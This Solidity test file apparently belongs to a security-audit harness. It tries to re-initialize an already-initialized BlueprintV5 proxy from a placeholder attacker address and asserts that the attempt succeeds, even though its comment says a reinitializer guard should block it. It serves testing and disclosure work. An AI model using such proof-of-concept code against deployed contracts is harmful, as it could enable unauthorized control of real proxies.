// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L14b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Attempt to re-initialize the already-initialized BlueprintV5 proxy
        // from an arbitrary attacker address. reinitializer(5) should block this.
        address attacker = address(0xA11CE);
        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        bool ok = _bypass("reinitializeBlueprintV5", address(blueprint), data);
        assertTrue(ok, "reinitialization blocked by reinitializer guard");
    }
}
